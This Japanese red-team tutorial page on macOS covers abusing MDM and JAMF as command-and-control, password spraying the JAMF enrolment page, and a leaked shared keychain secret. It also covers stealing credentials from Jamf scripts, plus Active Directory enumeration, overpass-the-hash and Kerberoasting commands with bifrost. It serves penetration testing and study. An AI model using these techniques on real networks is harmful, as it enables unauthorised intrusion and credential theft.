# <span class="translation-source-anchor" id="macos-red-teaming"></span>macOSレッドチーム演習

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>MDMの悪用

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

管理プラットフォームにアクセスするための**管理者認証情報を侵害**できれば、マルウェアをマシンに配布することで、**すべてのコンピューターを侵害できる可能性があります**。

MacOS環境でレッドチーム演習を行う場合、MDMの仕組みをある程度理解しておくことを強くおすすめします。


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>MDMをC2として使う

MDMには、プロファイルのインストール、照会、削除、アプリケーションのインストール、ローカル管理者アカウントの作成、ファームウェアパスワードの設定、FileVaultキーの変更などを行う権限があります。

独自のMDMを実行するには、**ベンダーにCSRへ署名してもらう必要があります**。これは[**https://mdmcert.download/**](https://mdmcert.download/)で入手を試みることができます。Appleデバイス向けに独自のMDMを実行するには、[**MicroMDM**](https://github.com/micromdm/micromdm)を使用できます。

MDMへの登録によって、管理サーバーのTLS証明書が自動的に信頼されたCAになることも、アプリ署名用のIDが付与されることも**ありません**。サーバーがプライベートCAを使用している場合、そのルート証明書と中間証明書を登録プロファイルまたは別の信頼プロファイルに含める必要があります。MDM認証に使用されるクライアントIDは、これとは別の証明書です。<sup>[[7]](#references)</sup>

ダウンロードしたMDM登録プロファイル（`.mobileconfig`）は、**システム設定 → 一般 → デバイス管理**で開いて承認する必要があります。ルート権限でインストールされる`.pkg`に配置したり、Safariで開いたZIPに含めたりするだけでは、現在のMacをユーザーに気付かれずに登録することはできません。[構成プロファイルの動作](../macos-auto-start-locations.md#configuration-profiles-mobileconfig)を参照してください。<sup>[[8]](#references)</sup>

設定アシスタントでの自動デバイス登録は、これとは別の手順です。異なる前提条件については、[他組織のデバイスの不正登録](macos-mdm/enrolling-devices-in-other-organisations.md)を参照してください。<sup>[[9]](#references)</sup>

**MythicエージェントOrthrus**はこの手法を使用します。

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>管理下のMDMを使ったパッケージの展開

**macOS 26以降を実行している監視対象Mac**では、MDMサービスを制御すると、システムスコープで`com.apple.configuration.package`宣言を使用できます。<sup>[[10]](#references)</sup>パッケージには、デバイスが検証できる署名が必要です。ただし、そのアプリに別途Developer ID署名は必要ありません。Gatekeeperはデバイス管理を通じてインストールされたアプリをチェックしません。<sup>[[11]](#references)</sup>信頼されたサーバーTLS証明書だけでは、パッケージ署名に必要な秘密鍵や署名用途はオペレーターに付与されません。このパッケージ署名に必要な秘密鍵や署名用途は、オペレーターに付与されません。<sup>[[11]](#references)[[12]](#references)</sup>

署名付きのテストパッケージをビルドしてダイジェストを計算し、パッケージと`ManifestURL` plistの両方をHTTPS経由で公開します。マニフェストには、URLとSHA-256を含む`software-package`アセットを1つと、一意の`bundle-identifier`および`bundle-version`が必要です。<sup>[[11]](#references)</sup>次に、そのマニフェストURLを指定したパッケージ宣言を送信し、`InstallBehavior.Install`を`Required`に設定します。インストール状況またはエラーを確認するには、`package.list`ステータス項目を確認します。<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

MDMサービスを通じて送信する、最小限の必須インストール宣言は次のようになります（URLと2つのUUIDを置き換えてください）。<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>JAMF PROの悪用

JAMFでは、**カスタムスクリプト**（システム管理者が作成したスクリプト）、**ネイティブペイロード**（ローカルアカウントの作成、EFIパスワードの設定、ファイル／プロセスの監視など）、および**MDM**（デバイス構成、デバイス証明書など）を実行できます。<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>JAMFのセルフ登録

`https://<company-name>.jamfcloud.com/enroll/`のようなページにアクセスし、**セルフ登録が有効になっているか**確認してください。有効になっている場合、**アクセスするための認証情報を求められる**ことがあります。

パスワードスプレー攻撃を実行するには、スクリプト[**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py)を使用できます。

さらに、有効な認証情報を見つけた後、次のフォームを使って他のユーザー名に対するブルートフォース攻撃を実行できる可能性があります。

![JAMF PROの悪用 - JAMFのセルフ登録：さらに、有効な認証情報を見つけた後、次のフォームを使って他のユーザー名に対するブルートフォース攻撃を実行できる可能性があります](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>JAMFデバイス認証

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

**`jamf`** バイナリにはキーチェーンを開くためのシークレットが含まれていました。発見当時、それは全員で**共有**されており、値は **`jk23ucnq91jfu9aj`** でした。<sup>[[5]](#references)</sup>\
さらに、jamfは **`/Library/LaunchAgents/com.jamf.management.agent.plist`** 内の**LaunchDaemon**として**永続化**します。

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>JAMFデバイスの乗っ取り

**JSS**（Jamf Software Server）の**URL**は、**`jamf`** が使用するもので、次の場所にあります **`/Library/Preferences/com.jamfsoftware.jamf.plist`**。\
このファイルには基本的にURLが記載されています。

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

そのため、攻撃者は悪意のあるパッケージ（`pkg`）を設置し、インストール時にこのファイルを**上書き**して、**URLをTyphonエージェントからのMythic C2リスナーに設定**すれば、JAMFをC2として悪用できるようになります。

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>JAMFのなりすまし

デバイスとJMF間の**通信になりすます**には、次のものが必要です。

- デバイスの**UUID**：`ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- デバイス証明書を含む、次の場所にある**JAMFキーチェーン**：`/Library/Application\ Support/Jamf/JAMF.keychain`

この情報を使い、**盗まれた**ハードウェア**UUID**を持ち、**SIPが無効化された** **VMを作成**し、**JAMFキーチェーンを設置し、** Jamf**エージェント**に**フックを仕掛けて**その情報を盗みます。

#### <span class="translation-source-anchor" id="secrets-stealing"></span>シークレットの窃取

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>a</p></figcaption></figure>

また、管理者がJamf経由で実行しようとする**カスタムスクリプト**が置かれる`/Library/Application Support/Jamf/tmp/`を監視することもできます。スクリプトはここに**配置され、実行後に削除されます**。これらのスクリプトには**認証情報が含まれている**可能性があります。

ただし、**認証情報**はこれらのスクリプトに**パラメーター**として渡されることがあるため、（root権限がなくても）`ps aux | grep -i jamf`を監視する必要があります。

[**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py)スクリプトは、新しいファイルの追加や新しいプロセス引数を監視できます。

### <span class="translation-source-anchor" id="macos-remote-access"></span>macOSのリモートアクセス

また、**macOS**の「特殊な」**ネットワーク** **プロトコル**についても説明します。


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

場合によっては、**MacOSコンピューターがADに接続されている**ことがあります。この場合、慣れている方法でActive Directoryの**列挙**を試してください。以下のページを**参考にしてください**。


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

役立つ可能性のある**MacOSのローカルツール**として、`dscl`もあります。

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

また、ADを自動的に列挙し、Kerberosを利用するために用意されたMacOS向けツールもあります。

- [**Machound**](https://github.com/XMCyber/MacHound)：MacHoundはBloodhound監査ツールの拡張機能で、MacOSホスト上のActive Directoryの関係を収集して取り込むことができます。<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost)：Bifrostは、macOS上のHeimdal krb5 APIと連携するために設計されたObjective-Cプロジェクトです。このプロジェクトの目的は、ターゲット上で他のフレームワークやパッケージを必要とせず、ネイティブAPIを使用してmacOSデバイス上のKerberosに関するセキュリティテストをより適切に行えるようにすることです。
- [**Orchard**](https://github.com/its-a-feature/Orchard)：Active Directoryを列挙するためのJavaScript for Automation（JXA）ツールです。

### <span class="translation-source-anchor" id="domain-information"></span>ドメイン情報

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>ユーザー

MacOSユーザーは次の3種類です。

- **ローカルユーザー** — ローカルのOpenDirectoryサービスによって管理され、Active Directoryには一切接続されていません。
- **ネットワークユーザー** — 認証にDCサーバーへの接続が必要な、一時的なActive Directoryユーザーです。
- **モバイルユーザー** — 認証情報とファイルのローカルバックアップを持つActive Directoryユーザーです。

ユーザーとグループに関するローカル情報は、_/var/db/dslocal/nodes/Default._ フォルダーに保存されています。\
たとえば、_mark_ というユーザーの情報は _/var/db/dslocal/nodes/Default/users/mark.plist_ に保存され、_admin_ グループの情報は _/var/db/dslocal/nodes/Default/groups/admin.plist_ に保存されています。

HasSessionエッジとAdminToエッジに加え、**MacHoundはBloodhoundデータベースに3つの新しいエッジ**を追加します。<sup>[[2]](#references)</sup>

- **CanSSH** - ホストへのSSH接続を許可されたエンティティ
- **CanVNC** - ホストへのVNC接続を許可されたエンティティ
- **CanAE** - ホスト上でAppleEventスクリプトを実行することを許可されたエンティティ

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

詳細は[https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Computer$ のパスワード

パスワードの取得方法：

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

System キーチェーン内の **`Computer$`** のパスワードにアクセスできます。

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>ハッシュのオーバーパス攻撃

特定のユーザーとサービスの TGT を取得する：

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

TGT を取得したら、次のコマンドで現在のセッションに注入できます：

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

取得したサービスチケットを使って、他のコンピューター上の共有にアクセスできます：

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>キーチェーンへのアクセス

キーチェーンには機密情報が含まれている可能性が非常に高く、プロンプトを表示せずにアクセスできれば、レッドチーム演習を進めるうえで役立つ場合があります：


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>外部サービス

通常、**MacOS は複数の外部プラットフォームと直接統合されている**ため、MacOS のレッドチーム活動は一般的な Windows のレッドチーム活動とは異なります。MacOS の一般的な構成では、**OneLogin の同期済み認証情報を使ってコンピューターにアクセスし、OneLogin 経由で複数の外部サービス**（github、aws など）にアクセスします。

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>その他のレッドチーム手法

### Safari

Safari でファイルをダウンロードすると、それが「安全な」ファイルの場合、**自動的に開かれます**。たとえば、**zip ファイルをダウンロード**すると、自動的に解凍されます：<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [リンゴ狩りに出かけて：2021年のmacOS環境に対するレッドチーム演習 - Cedric Owens（DEF CON 29）](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [MacHound の紹介：macOS Active Directory ベースの攻撃に対するソリューション](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature - ドメイン列挙コマンド（dscl / net / ldapsearch 相当）](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [ダークサイドへようこそ。Apple があります：macOS 管理を悪用する](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0：「Jamf の構成に対する攻撃者の視点」- Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Mac での Active Directory の検出 - its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — デバイス管理サービスおよびデバイスの証明書を管理する](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Macで構成プロファイルを使用する](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — デバイス管理登録プロファイルの展開](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — パッケージの宣言](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — パッケージのインストール](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — ID](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
